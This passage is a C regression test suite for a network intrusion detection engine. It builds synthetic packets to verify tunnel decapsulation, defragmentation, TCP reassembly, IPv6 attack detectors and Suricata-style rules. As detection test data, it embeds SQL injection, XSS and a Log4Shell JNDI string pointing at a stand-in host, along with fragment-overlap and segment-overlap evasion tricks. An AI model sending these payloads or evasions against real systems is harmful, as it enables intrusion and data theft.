/*
 * test_faz1_warden_v4.c — Comprehensive Regression & Verification Suite for Faz 1
 *
 * Verifies every Faz 1 WARDEN v4 & SIPHON upgrade:
 *  1. DLT_LINUX_SLL / DLT_LINUX_SLL2 + GRE / VXLAN / MPLS / IP-in-IP tunnels +
 *     tcp_stream.c Ethernet padding strip
 *  2. IPv4 & IPv6 Defragmentation + overlapping-fragment evasion detection
 *  3. Live Stateful TCP Stream Reassembly (2-segment split SQLi, out-of-order
 *     segments, conflicting overlapping TCP segment evasion)
 *  4. Full IPv6 security pipeline (Rogue RA, NDP Spoof, Rogue DHCPv6, IPv6 SYN
 *     Port Scan, IPv6 L7 payload) + IPv6 Flight Recorder matching
 *  5. Suricata 7 Engine (PCRE \d/\s/(?:...), flowbits set/noalert/isset/unset,
 *     http.host/user_agent/stat_code, dsize/urilen/bsize/endswith/isdataat/
 *     byte_test/byte_jump, port 443 cleartext non-TLS inspection, high-port
 *     HTTP response is_request=0 FP fix, Rule Manager enable/disable/severity/dryrun)
 *  6. JA4+ family (JA4S, JA4H, JA4X, HASSH, JA4SSH), QUIC v2 (RFC 9369) +
 *     multi-packet ML-KEM CRYPTO reassembly (SNI + QUIC JA4), TLS decrypt ->
 *     WARDEN bridge (ids_process_decrypted_payload)
 *  7. Deep DNS (0xC0 compression pointer Answer RR decoding, single-packet CDN
 *     non-FP vs 3x high-entropy tunneling, NXDOMAIN ratio DGA storm, Fast-Flux C2)
 */
#include "warden.h"
#include "warden_sig.h"
#include "warden_defrag.h"
#include "warden_stream.h"
#include "telemetry_log.h"
#include "siphon.h"
#include "tcp_stream.h"
#include "flight_rec.h"
#include "quic_sni.h"
#include "app_config.h"

#include <arpa/inet.h>
#include <assert.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/stat.h>
#include <unistd.h>

#ifdef HAVE_OPENSSL
#include <openssl/evp.h>
#include <openssl/hmac.h>
#endif

#ifndef DLT_EN10MB
#define DLT_EN10MB 1
#endif
#ifndef DLT_LINUX_SLL
#define DLT_LINUX_SLL 113
#endif
#ifndef DLT_LINUX_SLL2
#define DLT_LINUX_SLL2 276
#endif

static uint32_t ip4_host(const char *s) {
    struct in_addr a;
    assert(inet_pton(AF_INET, s, &a) == 1);
    return ntohl(a.s_addr);
}

static int has_alert(const char *substr) {
    static IdsGuiAlert arr[IDS_MAX_GUI_ALERTS];
    int n = ids_get_alerts_snapshot(arr, IDS_MAX_GUI_ALERTS);
    for (int i = 0; i < n; i++) {
        if (strstr(arr[i].sig_name, substr) != NULL) return 1;
    }
    return 0;
}

static int build_ipv4_tcp(uint8_t *buf, int cap, const char *sip, const char *dip,
                          uint16_t sp, uint16_t dp, uint32_t seq, uint8_t flags,
                          const uint8_t *pay, int plen) {
    int tot = 20 + 20 + plen;
    assert(tot <= cap);
    memset(buf, 0, (size_t)tot);
    buf[0] = 0x45;
    buf[2] = (uint8_t)(tot >> 8);
    buf[3] = (uint8_t)(tot & 0xFF);
    buf[8] = 64;
    buf[9] = 6;
    struct in_addr sa, da;
    inet_pton(AF_INET, sip, &sa);
    inet_pton(AF_INET, dip, &da);
    memcpy(buf + 12, &sa.s_addr, 4);
    memcpy(buf + 16, &da.s_addr, 4);
    uint8_t *t = buf + 20;
    t[0] = (uint8_t)(sp >> 8); t[1] = (uint8_t)(sp & 0xFF);
    t[2] = (uint8_t)(dp >> 8); t[3] = (uint8_t)(dp & 0xFF);
    t[4] = (uint8_t)(seq >> 24); t[5] = (uint8_t)(seq >> 16);
    t[6] = (uint8_t)(seq >> 8);  t[7] = (uint8_t)(seq & 0xFF);
    t[12] = 0x50;
    t[13] = flags;
    if (pay && plen > 0) memcpy(t + 20, pay, (size_t)plen);
    return tot;
}

static int build_eth_frame(uint8_t *buf, int cap, const uint8_t smac[6], const uint8_t dmac[6],
                           uint16_t etype, const uint8_t *l3, int l3len) {
    assert(14 + l3len <= cap);
    memcpy(buf, dmac, 6);
    memcpy(buf + 6, smac, 6);
    buf[12] = (uint8_t)(etype >> 8);
    buf[13] = (uint8_t)(etype & 0xFF);
    memcpy(buf + 14, l3, (size_t)l3len);
    return 14 + l3len;
}

static void feed_dlt(int dlt, const uint8_t *frame, int flen) {
    PacketRecord pr;
    memset(&pr, 0, sizeof(pr));
    pr.length = flen;
    pr.timestamp = (double)time(NULL);
    ids_process_packet_dlt(dlt, &pr, frame, flen);
}

/* ==================================================================
 *  1. DLT_LINUX_SLL / SLL2, Tunnel Decapsulation, & tcp_stream Padding
 * ================================================================== */
static void test_dlt_tunnels_and_padding(void) {
    printf("[1/7] Testing DLT SLL/SLL2, GRE/VXLAN/MPLS/IP-in-IP tunnels, and Ethernet padding strip...\n");
    ids_init();
    ids_scope_set_allow_all(1);
    const uint8_t smac[6] = { 0x02, 0x11, 0x22, 0x33, 0x44, 0x55 };
    const uint8_t dmac[6] = { 0x02, 0xAA, 0xBB, 0xCC, 0xDD, 0xEE };

    /* 1a. DLT_LINUX_SLL2 (20B header) carrying SQLi */
    ids_clear_alerts();
    const char *sqli = "GET /login?u=1%20UNION%20SELECT%201,2 HTTP/1.1\r\nHost: t\r\n\r\n";
    uint8_t ip4[256], sll2[300];
    int ip4_len = build_ipv4_tcp(ip4, sizeof(ip4), "198.51.100.11", "192.168.10.2",
                                 50001, 80, 1000, 0x18, (const uint8_t *)sqli, (int)strlen(sqli));
    memset(sll2, 0, 20);
    sll2[0] = 0x08; sll2[1] = 0x00; /* IPv4 */
    sll2[11] = 6;
    memcpy(sll2 + 12, smac, 6);
    memcpy(sll2 + 20, ip4, (size_t)ip4_len);
    feed_dlt(DLT_LINUX_SLL2, sll2, 20 + ip4_len);
    assert(has_alert("SQL"));

    /* 1b. GRE tunnel carrying Log4Shell */
    ids_clear_alerts();
    const char *jndi = "GET / HTTP/1.1\r\nX-Api: ${jndi:ldap://evil.test/a}\r\n\r\n";
    ip4_len = build_ipv4_tcp(ip4, sizeof(ip4), "198.51.100.12", "192.168.10.3",
                             50002, 80, 1000, 0x18, (const uint8_t *)jndi, (int)strlen(jndi));
    uint8_t outer[400], frame[420];
    int gre_tot = 20 + 4 + ip4_len;
    memset(outer, 0, 24);
    outer[0] = 0x45; outer[2] = (uint8_t)(gre_tot >> 8); outer[3] = (uint8_t)(gre_tot & 0xFF);
    outer[8] = 64; outer[9] = 47; /* GRE */
    struct in_addr oa, ob;
    inet_pton(AF_INET, "10.0.0.1", &oa); inet_pton(AF_INET, "10.0.0.2", &ob);
    memcpy(outer + 12, &oa.s_addr, 4); memcpy(outer + 16, &ob.s_addr, 4);
    outer[22] = 0x08; outer[23] = 0x00; /* GRE inner IPv4 */
    memcpy(outer + 24, ip4, (size_t)ip4_len);
    int flen = build_eth_frame(frame, sizeof(frame), smac, dmac, 0x0800, outer, gre_tot);
    feed_dlt(DLT_EN10MB, frame, flen);
    assert(has_alert("Log4Shell"));

    /* 1c. VXLAN (UDP/4789) tunnel carrying XSS */
    ids_clear_alerts();
    const char *xss = "GET /search?q=<script>alert(1)</script> HTTP/1.1\r\nHost: x\r\n\r\n";
    ip4_len = build_ipv4_tcp(ip4, sizeof(ip4), "198.51.100.13", "192.168.10.4",
                             50003, 80, 1000, 0x18, (const uint8_t *)xss, (int)strlen(xss));
    uint8_t inner_eth[320];
    int ieth_len = build_eth_frame(inner_eth, sizeof(inner_eth), smac, dmac, 0x0800, ip4, ip4_len);
    int vxlan_tot = 20 + 8 + 8 + ieth_len;
    memset(outer, 0, 36);
    outer[0] = 0x45; outer[2] = (uint8_t)(vxlan_tot >> 8); outer[3] = (uint8_t)(vxlan_tot & 0xFF);
    outer[8] = 64; outer[9] = 17; /* UDP */
    memcpy(outer + 12, &oa.s_addr, 4); memcpy(outer + 16, &ob.s_addr, 4);
    outer[20] = 0xC0; outer[21] = 0x00;
    outer[22] = (uint8_t)(4789 >> 8); outer[23] = (uint8_t)(4789 & 0xFF);
    int ulen = 8 + 8 + ieth_len;
    outer[24] = (uint8_t)(ulen >> 8); outer[25] = (uint8_t)(ulen & 0xFF);
    outer[28] = 0x08; /* VXLAN I-flag */
    memcpy(outer + 36, inner_eth, (size_t)ieth_len);
    flen = build_eth_frame(frame, sizeof(frame), smac, dmac, 0x0800, outer, vxlan_tot);
    feed_dlt(DLT_EN10MB, frame, flen);
    assert(has_alert("XSS"));

    /* 1d. MPLS label stack (0x8847) carrying SQLi */
    ids_clear_alerts();
    ip4_len = build_ipv4_tcp(ip4, sizeof(ip4), "198.51.100.14", "192.168.10.5",
                             50004, 80, 1000, 0x18, (const uint8_t *)sqli, (int)strlen(sqli));
    uint8_t mpls_l3[320];
    mpls_l3[0] = 0x00; mpls_l3[1] = 0x01; mpls_l3[2] = 0x01; mpls_l3[3] = 64; /* BoS=1 */
    memcpy(mpls_l3 + 4, ip4, (size_t)ip4_len);
    flen = build_eth_frame(frame, sizeof(frame), smac, dmac, 0x8847, mpls_l3, 4 + ip4_len);
    feed_dlt(DLT_EN10MB, frame, flen);
    assert(has_alert("SQL"));

    /* 1e. tcp_stream_follow_pcap Ethernet trailing padding clamp */
    char ppath[] = "/tmp/ashwire_faz1_pad_XXXXXX";
    int fd = mkstemp(ppath);
    assert(fd >= 0);
    FILE *pf = fdopen(fd, "wb");
    assert(pf != NULL);
    /* PCAP global header (little-endian, DLT_EN10MB=1) */
    uint32_t gh[6] = { 0xa1b2c3d4u, 0x00040002u, 0, 0, 65535u, 1u };
    fwrite(gh, 4, 6, pf);
    /* Build 6-byte TCP payload "HELLO!" inside 60-byte padded Ethernet frame */
    uint8_t pad_ip[64], pad_eth[64];
    int pi_len = build_ipv4_tcp(pad_ip, sizeof(pad_ip), "10.1.1.1", "10.1.1.2",
                                40000, 80, 100, 0x18, (const uint8_t *)"HELLO!", 6);
    assert(pi_len == 46);
    memset(pad_eth, 0xAA, 60); /* trailing Ethernet padding bytes */
    build_eth_frame(pad_eth, sizeof(pad_eth), smac, dmac, 0x0800, pad_ip, pi_len);
    uint32_t ph[4] = { 1700000000u, 0u, 60u, 60u };
    fwrite(ph, 4, 4, pf);
    fwrite(pad_eth, 1, 60, pf);
    fclose(pf);

    TcpStreamPair pair;
    memset(&pair, 0, sizeof(pair));
    char terr[128] = {0};
    assert(tcp_stream_follow_pcap(ppath, "10.1.1.1", 40000, "10.1.1.2", 80,
                                  TCP_STREAM_MAX_BYTES_DEFAULT, &pair,
                                  terr, sizeof(terr)) == 0);
    assert(pair.c2s_len == 6 && memcmp(pair.c2s, "HELLO!", 6) == 0);
    tcp_stream_free(&pair);
    unlink(ppath);
    ids_cleanup();
    printf("    OK\n");
}

/* ==================================================================
 *  2. IPv4 & IPv6 Defragmentation + Overlap Evasion Detection
 * ================================================================== */
static void test_ip_defrag_and_overlap(void) {
    printf("[2/7] Testing IPv4 & IPv6 defragmentation and overlap evasion detection...\n");
    ids_init();
    ids_scope_set_allow_all(1);
    const uint8_t smac[6] = { 0x02, 0x22, 0x22, 0x22, 0x22, 0x22 };
    const uint8_t dmac[6] = { 0x02, 0x33, 0x33, 0x33, 0x33, 0x33 };

    /* 2a. Split SQLi across 2 IPv4 fragments (offset 0 MF=1, offset 32 MF=0) */
    ids_clear_alerts();
    const char *pay = "GET /q=1 UNION SELECT * FROM users HTTP/1.1\r\nHost: a\r\n\r\n";
    uint8_t full_ip[256];
    int full_len = build_ipv4_tcp(full_ip, sizeof(full_ip), "198.51.100.20", "192.168.10.20",
                                  51000, 80, 500, 0x18, (const uint8_t *)pay, (int)strlen(pay));
    int l4_tot = full_len - 20;
    int split = 32; /* multiple of 8 bytes */
    assert(l4_tot > split);

    uint8_t f1[128], f2[256], eth[300];
    memcpy(f1, full_ip, 20);
    f1[2] = (uint8_t)((20 + split) >> 8); f1[3] = (uint8_t)((20 + split) & 0xFF);
    f1[4] = 0x12; f1[5] = 0x34; /* IP ID */
    f1[6] = 0x20; f1[7] = 0x00; /* MF=1, off=0 */
    memcpy(f1 + 20, full_ip + 20, (size_t)split);
    int e1 = build_eth_frame(eth, sizeof(eth), smac, dmac, 0x0800, f1, 20 + split);
    feed_dlt(DLT_EN10MB, eth, e1);
    assert(!has_alert("SQL")); /* not yet complete */

    int rem = l4_tot - split;
    memcpy(f2, full_ip, 20);
    f2[2] = (uint8_t)((20 + rem) >> 8); f2[3] = (uint8_t)((20 + rem) & 0xFF);
    f2[4] = 0x12; f2[5] = 0x34; /* same IP ID */
    uint16_t fo = (uint16_t)(split / 8);
    f2[6] = (uint8_t)(fo >> 8); f2[7] = (uint8_t)(fo & 0xFF); /* MF=0 */
    memcpy(f2 + 20, full_ip + 20 + split, (size_t)rem);
    int e2 = build_eth_frame(eth, sizeof(eth), smac, dmac, 0x0800, f2, 20 + rem);
    feed_dlt(DLT_EN10MB, eth, e2);
    assert(has_alert("SQL")); /* reassembled & detected! */

    /* 2b. Conflicting overlapping IPv4 fragment -> Overlap Evasion alert */
    ids_clear_alerts();
    f1[4] = 0x56; f1[5] = 0x78;
    e1 = build_eth_frame(eth, sizeof(eth), smac, dmac, 0x0800, f1, 20 + split);
    feed_dlt(DLT_EN10MB, eth, e1);
    /* Send overlapping fragment at offset 8 (1*8) with conflicting bytes */
    uint8_t fov[64];
    memcpy(fov, f1, 20);
    fov[2] = 0; fov[3] = 20 + 16;
    fov[6] = 0x00; fov[7] = 0x01; /* offset = 8, MF=0 */
    memset(fov + 20, 'Z', 16);
    int eov = build_eth_frame(eth, sizeof(eth), smac, dmac, 0x0800, fov, 36);
    feed_dlt(DLT_EN10MB, eth, eov);
    assert(has_alert("IP Fragment Overlap"));

    /* 2c. IPv6 Fragment Extension Header (44) reassembly */
    ids_clear_alerts();
    uint8_t tcp6[160];
    int t6len = 20 + (int)strlen(pay);
    memset(tcp6, 0, (size_t)t6len);
    tcp6[0] = 0xC8; tcp6[1] = 0x00; tcp6[2] = 0x00; tcp6[3] = 80;
    tcp6[12] = 0x50; tcp6[13] = 0x18;
    memcpy(tcp6 + 20, pay, strlen(pay));
    uint8_t ip6_1[200], ip6_2[200];
    struct in6_addr s6, d6;
    inet_pton(AF_INET6, "2001:db8::10", &s6);
    inet_pton(AF_INET6, "2001:db8::20", &d6);
    /* Frag 1: offset 0, M=1, 32 bytes */
    memset(ip6_1, 0, 48);
    ip6_1[0] = 0x60; ip6_1[4] = 0; ip6_1[5] = (uint8_t)(8 + 32);
    ip6_1[6] = 44; ip6_1[7] = 64;
    memcpy(ip6_1 + 8, &s6, 16); memcpy(ip6_1 + 24, &d6, 16);
    ip6_1[40] = 6; /* NH=TCP */
    ip6_1[42] = 0x00; ip6_1[43] = 0x01; /* off=0, M=1 */
    ip6_1[47] = 0x99; /* frag ID */
    memcpy(ip6_1 + 48, tcp6, 32);
    e1 = build_eth_frame(eth, sizeof(eth), smac, dmac, 0x86DD, ip6_1, 48 + 32);
    feed_dlt(DLT_EN10MB, eth, e1);
    /* Frag 2: offset 32, M=0 */
    int rem6 = t6len - 32;
    memset(ip6_2, 0, 48);
    ip6_2[0] = 0x60; ip6_2[4] = (uint8_t)((8 + rem6) >> 8); ip6_2[5] = (uint8_t)((8 + rem6) & 0xFF);
    ip6_2[6] = 44; ip6_2[7] = 64;
    memcpy(ip6_2 + 8, &s6, 16); memcpy(ip6_2 + 24, &d6, 16);
    ip6_2[40] = 6;
    ip6_2[42] = 0x00; ip6_2[43] = 0x20; /* offset = 32 (4<<3), M=0 */
    ip6_2[47] = 0x99;
    memcpy(ip6_2 + 48, tcp6 + 32, (size_t)rem6);
    e2 = build_eth_frame(eth, sizeof(eth), smac, dmac, 0x86DD, ip6_2, 48 + rem6);
    feed_dlt(DLT_EN10MB, eth, e2);
    assert(has_alert("SQL"));

    ids_cleanup();
    printf("    OK\n");
}

/* ==================================================================
 *  3. Live Stateful TCP Stream Reassembly (Split, OOO, Overlap)
 * ================================================================== */
static void test_live_tcp_stream(void) {
    printf("[3/7] Testing live TCP stream reassembly (2-seg split, OOO, overlap evasion)...\n");
    ids_init();
    ids_scope_set_allow_all(1);
    const uint8_t smac[6] = { 0x02, 0x44, 0x44, 0x44, 0x44, 0x44 };
    const uint8_t dmac[6] = { 0x02, 0x55, 0x55, 0x55, 0x55, 0x55 };
    uint8_t ip4[256], eth[300];

    /* 3a. 3-way handshake + 2-segment split SQLi ("UNI" + "ON SELECT") */
    ids_clear_alerts();
    int l = build_ipv4_tcp(ip4, sizeof(ip4), "198.51.100.30", "192.168.10.30", 52001, 80, 1000, 0x02, NULL, 0);
    feed_dlt(DLT_EN10MB, eth, build_eth_frame(eth, sizeof(eth), smac, dmac, 0x0800, ip4, l));
    l = build_ipv4_tcp(ip4, sizeof(ip4), "192.168.10.30", "198.51.100.30", 80, 52001, 5000, 0x12, NULL, 0);
    feed_dlt(DLT_EN10MB, eth, build_eth_frame(eth, sizeof(eth), dmac, smac, 0x0800, ip4, l));
    l = build_ipv4_tcp(ip4, sizeof(ip4), "198.51.100.30", "192.168.10.30", 52001, 80, 1001, 0x10, NULL, 0);
    feed_dlt(DLT_EN10MB, eth, build_eth_frame(eth, sizeof(eth), smac, dmac, 0x0800, ip4, l));

    const char *p1 = "GET /item?id=1 UNI";
    const char *p2 = "ON SELECT password FROM users HTTP/1.1\r\nHost: x\r\n\r\n";
    l = build_ipv4_tcp(ip4, sizeof(ip4), "198.51.100.30", "192.168.10.30", 52001, 80,
                       1001, 0x18, (const uint8_t *)p1, (int)strlen(p1));
    feed_dlt(DLT_EN10MB, eth, build_eth_frame(eth, sizeof(eth), smac, dmac, 0x0800, ip4, l));
    assert(!has_alert("SQL"));
    l = build_ipv4_tcp(ip4, sizeof(ip4), "198.51.100.30", "192.168.10.30", 52001, 80,
                       1001 + (uint32_t)strlen(p1), 0x18, (const uint8_t *)p2, (int)strlen(p2));
    feed_dlt(DLT_EN10MB, eth, build_eth_frame(eth, sizeof(eth), smac, dmac, 0x0800, ip4, l));
    /* What the server makes of it decides how serious it is. */
    const char *ok = "HTTP/1.1 200 OK\r\nContent-Length: 0\r\n\r\n";
    l = build_ipv4_tcp(ip4, sizeof(ip4), "192.168.10.30", "198.51.100.30", 80, 52001,
                       5001, 0x18, (const uint8_t *)ok, (int)strlen(ok));
    feed_dlt(DLT_EN10MB, eth, build_eth_frame(eth, sizeof(eth), dmac, smac, 0x0800, ip4, l));
    assert(has_alert("SQL"));

    /* 3b. Out-of-order TCP segments (seg 2 arrives before seg 1) */
    ids_clear_alerts();
    const char *o1 = "GET /?x=<scr";
    const char *o2 = "ipt>alert(1)</script> HTTP/1.1\r\nHost: y\r\n\r\n";
    l = build_ipv4_tcp(ip4, sizeof(ip4), "198.51.100.31", "192.168.10.31", 52002, 80, 2000, 0x02, NULL, 0);
    feed_dlt(DLT_EN10MB, eth, build_eth_frame(eth, sizeof(eth), smac, dmac, 0x0800, ip4, l));
    /* Segment 2 FIRST (out of order) */
    l = build_ipv4_tcp(ip4, sizeof(ip4), "198.51.100.31", "192.168.10.31", 52002, 80,
                       2001 + (uint32_t)strlen(o1), 0x18, (const uint8_t *)o2, (int)strlen(o2));
    feed_dlt(DLT_EN10MB, eth, build_eth_frame(eth, sizeof(eth), smac, dmac, 0x0800, ip4, l));
    assert(!has_alert("XSS"));
    /* Segment 1 arrives -> triggers contiguous OOO flush -> XSS detected! */
    l = build_ipv4_tcp(ip4, sizeof(ip4), "198.51.100.31", "192.168.10.31", 52002, 80,
                       2001, 0x18, (const uint8_t *)o1, (int)strlen(o1));
    feed_dlt(DLT_EN10MB, eth, build_eth_frame(eth, sizeof(eth), smac, dmac, 0x0800, ip4, l));
    assert(has_alert("XSS"));

    /* 3c. Conflicting overlapping TCP segment -> TCP Segment Overlap Evasion alert */
    ids_clear_alerts();
    const char *chaff = "GET /?x=AAAA"; /* same seq 2001, different bytes! */
    l = build_ipv4_tcp(ip4, sizeof(ip4), "198.51.100.31", "192.168.10.31", 52002, 80,
                       2001, 0x18, (const uint8_t *)chaff, (int)strlen(chaff));
    feed_dlt(DLT_EN10MB, eth, build_eth_frame(eth, sizeof(eth), smac, dmac, 0x0800, ip4, l));
    assert(has_alert("TCP Segment Overlap"));

    ids_cleanup();
    printf("    OK\n");
}

/* ==================================================================
 *  4. Full IPv6 Security Pipeline & IPv6 Flight Recorder
 * ================================================================== */
static void test_ipv6_and_flight_rec(void) {
    printf("[4/7] Testing IPv6 detectors (Rogue RA, NDP Spoof, DHCPv6, SYN Scan) & IPv6 FlightRec...\n");
    ids_init();
    ids_set_mac_context("02:aa:bb:cc:dd:01", "02:aa:bb:cc:dd:fe", "192.168.10.1", "192.168.10.5");
    const char *scope_v4[] = { "192.168.10.5" };
    ids_scope_set(scope_v4, 1); /* IPv4-only scope must STILL inspect LAN IPv6 NDP/RA/DHCPv6! */

    const uint8_t rogue_mac[6] = { 0x02, 0xde, 0xad, 0xbe, 0xef, 0x01 };
    const uint8_t legit_mac[6] = { 0x02, 0xaa, 0xbb, 0xcc, 0xdd, 0xfe };
    const uint8_t mcast_mac[6] = { 0x33, 0x33, 0x00, 0x00, 0x00, 0x01 };
    uint8_t ip6[160], eth[200];
    struct in6_addr s6, d6, tgt6;

    /* 4a. Rogue IPv6 Router Advertisement (ICMPv6 type 134 from non-gateway MAC) */
    ids_clear_alerts();
    inet_pton(AF_INET6, "fe80::666", &s6);
    inet_pton(AF_INET6, "ff02::1", &d6);
    memset(ip6, 0, 56);
    ip6[0] = 0x60; ip6[5] = 16; ip6[6] = 58; ip6[7] = 255;
    memcpy(ip6 + 8, &s6, 16); memcpy(ip6 + 24, &d6, 16);
    ip6[40] = 134; /* RA */
    ip6[46] = 0x07; ip6[47] = 0x08; /* lifetime 1800s */
    feed_dlt(DLT_EN10MB, eth, build_eth_frame(eth, sizeof(eth), rogue_mac, mcast_mac, 0x86DD, ip6, 56));
    assert(has_alert("Rogue IPv6 Router Advertisement"));

    /* 4b. IPv6 NDP Spoofing (NA type 136 MAC change for same target) */
    ids_clear_alerts();
    inet_pton(AF_INET6, "fe80::1", &tgt6);
    memset(ip6, 0, 64);
    ip6[0] = 0x60; ip6[5] = 24; ip6[6] = 58; ip6[7] = 255;
    memcpy(ip6 + 8, &tgt6, 16); memcpy(ip6 + 24, &d6, 16);
    ip6[40] = 136; /* NA */
    memcpy(ip6 + 48, &tgt6, 16);
    feed_dlt(DLT_EN10MB, eth, build_eth_frame(eth, sizeof(eth), legit_mac, mcast_mac, 0x86DD, ip6, 64));
    assert(!has_alert("IPv6 NDP Spoofing"));
    feed_dlt(DLT_EN10MB, eth, build_eth_frame(eth, sizeof(eth), rogue_mac, mcast_mac, 0x86DD, ip6, 64));
    assert(has_alert("IPv6 NDP Spoofing"));

    /* 4c. Rogue DHCPv6 Server (UDP 547 -> 546, Advertise=2 from rogue MAC) */
    ids_clear_alerts();
    memset(ip6, 0, 56);
    ip6[0] = 0x60; ip6[5] = 16; ip6[6] = 17; ip6[7] = 64;
    memcpy(ip6 + 8, &s6, 16); memcpy(ip6 + 24, &d6, 16);
    ip6[40] = (uint8_t)(547 >> 8); ip6[41] = (uint8_t)(547 & 0xFF);
    ip6[42] = (uint8_t)(546 >> 8); ip6[43] = (uint8_t)(546 & 0xFF);
    ip6[44] = 0; ip6[45] = 16;
    ip6[48] = 2; /* DHCPv6 Advertise */
    feed_dlt(DLT_EN10MB, eth, build_eth_frame(eth, sizeof(eth), rogue_mac, mcast_mac, 0x86DD, ip6, 56));
    assert(has_alert("Rogue DHCPv6 Server"));

    /* 4d. IPv6 TCP SYN Port Scan: 22 ports, all of them closed */
    ids_clear_alerts();
    ids_scope_set_allow_all(1);
    inet_pton(AF_INET6, "2001:db8::99", &s6);
    inet_pton(AF_INET6, "2001:db8::1", &d6);
    for (int i = 0; i < 22; i++) {
        memset(ip6, 0, 60);
        ip6[0] = 0x60; ip6[5] = 20; ip6[6] = 6; ip6[7] = 64;
        memcpy(ip6 + 8, &s6, 16); memcpy(ip6 + 24, &d6, 16);
        uint16_t dp = (uint16_t)(100 + i);
        ip6[40] = 0xC0; ip6[41] = (uint8_t)i;
        ip6[42] = (uint8_t)(dp >> 8); ip6[43] = (uint8_t)(dp & 0xFF);
        ip6[52] = 0x50; ip6[53] = 0x02; /* SYN */
        feed_dlt(DLT_EN10MB, eth, build_eth_frame(eth, sizeof(eth), rogue_mac, legit_mac, 0x86DD, ip6, 60));
        uint8_t no[60];
        memcpy(no, ip6, 60);
        memcpy(no + 8, &d6, 16); memcpy(no + 24, &s6, 16);
        memcpy(no + 40, ip6 + 42, 2); memcpy(no + 42, ip6 + 40, 2);
        no[53] = 0x14; /* RST+ACK */
        feed_dlt(DLT_EN10MB, eth, build_eth_frame(eth, sizeof(eth), legit_mac, rogue_mac, 0x86DD, no, 60));
    }
    assert(has_alert("Rapid TCP SYN Port Scan"));

    /* 4e. IPv6 Flight Recorder evidence capture */
    char fdir[] = "/tmp/ashwire_faz1_fr_XXXXXX";
    assert(mkdtemp(fdir) != NULL);
    setenv("ASHWIRE_DATA_DIR", fdir, 1);
    flight_rec_init();
    flight_rec_set_window_sec(5, 0);
    double now_d = (double)time(NULL);
    int fl = build_eth_frame(eth, sizeof(eth), rogue_mac, legit_mac, 0x86DD, ip6, 60);
    flight_rec_push(eth, fl, fl, now_d, DLT_EN10MB);
    IdsGuiAlert al;
    memset(&al, 0, sizeof(al));
    al.alert_seq = 777;
    snprintf(al.src_ip, sizeof(al.src_ip), "2001:db8::99");
    snprintf(al.dst_ip, sizeof(al.dst_ip), "2001:db8::1");
    snprintf(al.sig_name, sizeof(al.sig_name), "Rapid TCP SYN Port Scan");
    snprintf(al.severity, sizeof(al.severity), "HIGH");
    flight_rec_on_alert(&al, 777, NULL);
    flight_rec_flush_pending();
    const char *ev_path = flight_rec_last_evidence_path();
    struct stat st;
    assert(ev_path && ev_path[0] && stat(ev_path, &st) == 0 && st.st_size > 24);
    unlink(ev_path);
    flight_rec_cleanup();
    char ev_dir[512];
    snprintf(ev_dir, sizeof(ev_dir), "%s/evidence", fdir);
    rmdir(ev_dir);
    rmdir(fdir);
    unsetenv("ASHWIRE_DATA_DIR");

    ids_cleanup();
    printf("    OK\n");
}

/* ==================================================================
 *  5. Suricata 7 Engine (PCRE, Flowbits, Modifiers, Port 443, Rule Mgr)
 * ================================================================== */
static void test_suricata7_and_rule_manager(void) {
    printf("[5/7] Testing Suricata 7 (PCRE, flowbits, modifiers, port 443, high-port HTTP, Rule Manager)...\n");
    ids_init();
    ids_scope_set_allow_all(1);
    wardensig_lock();
    wardensig_rules_clear();

    /* 5a. PCRE with \d, \s, (?:...) + http.host + http.user_agent + dsize + endswith */
    const char *r_pcre =
        "alert http any any -> any any (msg:\"Faz1 PCRE+Host+UA\"; "
        "http.host; content:\"c2.evil.test\"; endswith; "
        "http.user_agent; content:\"EvilBot\"; "
        "pkt_data; dsize:>40; pcre:\"/(?:cmd|exec)\\s*=\\s*\\d{3,5}/i\"; sid:910001; rev:1;)";
    assert(wardensig_rules_parse_line(r_pcre) == 1);

    /* 5b. Two-packet stateful flowbits chain: pkt1 sets bit (noalert), pkt2 fires! */
    const char *r_fb1 =
        "alert tcp any any -> any any (msg:\"Stage1 Auth\"; "
        "content:\"STAGE1_KNOCK\"; flowbits:set,my_chain; flowbits:noalert; sid:910002; rev:1;)";
    const char *r_fb2 =
        "alert tcp any any -> any any (msg:\"Stage2 Exec\"; "
        "flowbits:isset,my_chain; content:\"STAGE2_RUN\"; sid:910003; rev:1;)";
    assert(wardensig_rules_parse_line(r_fb1) == 1);
    assert(wardensig_rules_parse_line(r_fb2) == 1);

    /* 5c. byte_test + byte_jump + isdataat + bsize + urilen */
    const char *r_bin =
        "alert tcp any any -> any any (msg:\"Binary TLV Check\"; "
        "content:\"|aa bb|\"; byte_test:2,>,256,0,relative; byte_jump:2,0,relative; "
        "content:\"END\"; isdataat:!1,relative; sid:910004; rev:1;)";
    assert(wardensig_rules_parse_line(r_bin) == 1);

    const char *r_http_stat =
        "alert http any any -> any any (msg:\"HTTP 418 Teapot\"; "
        "http.stat_code; content:\"418\"; bsize:3; sid:910005; rev:1;)";
    assert(wardensig_rules_parse_line(r_http_stat) == 1);
    wardensig_unlock();

    WsPktView pv;
    memset(&pv, 0, sizeof(pv));
    pv.proto = 6;
    pv.src_ip = ip4_host("192.168.1.10");
    pv.dst_ip = ip4_host("93.184.216.34");
    pv.src_port = 55000;
    pv.dst_port = 80;
    pv.tcp_flags = 0x18;
    pv.established = 1;
    pv.is_request = 1;

    const char *req_ok =
        "GET /api?cmd = 4096 HTTP/1.1\r\nHost: sub.c2.evil.test\r\nUser-Agent: EvilBot/1.0\r\n\r\n";
    pv.payload = (const uint8_t *)req_ok;
    pv.payload_len = (int)strlen(req_ok);
    assert(wardensig_ext_rule_match(0, &pv) == 1);

    /* Host fails endswith */
    const char *req_badhost =
        "GET /api?cmd = 4096 HTTP/1.1\r\nHost: c2.evil.test.safe.org\r\nUser-Agent: EvilBot/1.0\r\n\r\n";
    pv.payload = (const uint8_t *)req_badhost;
    pv.payload_len = (int)strlen(req_badhost);
    assert(wardensig_ext_rule_match(0, &pv) == 0);

    /* Flowbits chain test */
    const char *s2 = "STAGE2_RUN now";
    pv.payload = (const uint8_t *)s2; pv.payload_len = (int)strlen(s2);
    assert(wardensig_ext_rule_match(2, &pv) == 0); /* bit not set yet -> must NOT fire */

    const char *s1 = "STAGE1_KNOCK hello";
    pv.payload = (const uint8_t *)s1; pv.payload_len = (int)strlen(s1);
    assert(wardensig_ext_rule_match(1, &pv) == 0); /* noalert suppresses alert, sets bit! */

    pv.payload = (const uint8_t *)s2; pv.payload_len = (int)strlen(s2);
    assert(wardensig_ext_rule_match(2, &pv) == 1); /* bit is set -> fires! */

    /* Binary byte_test + byte_jump + isdataat */
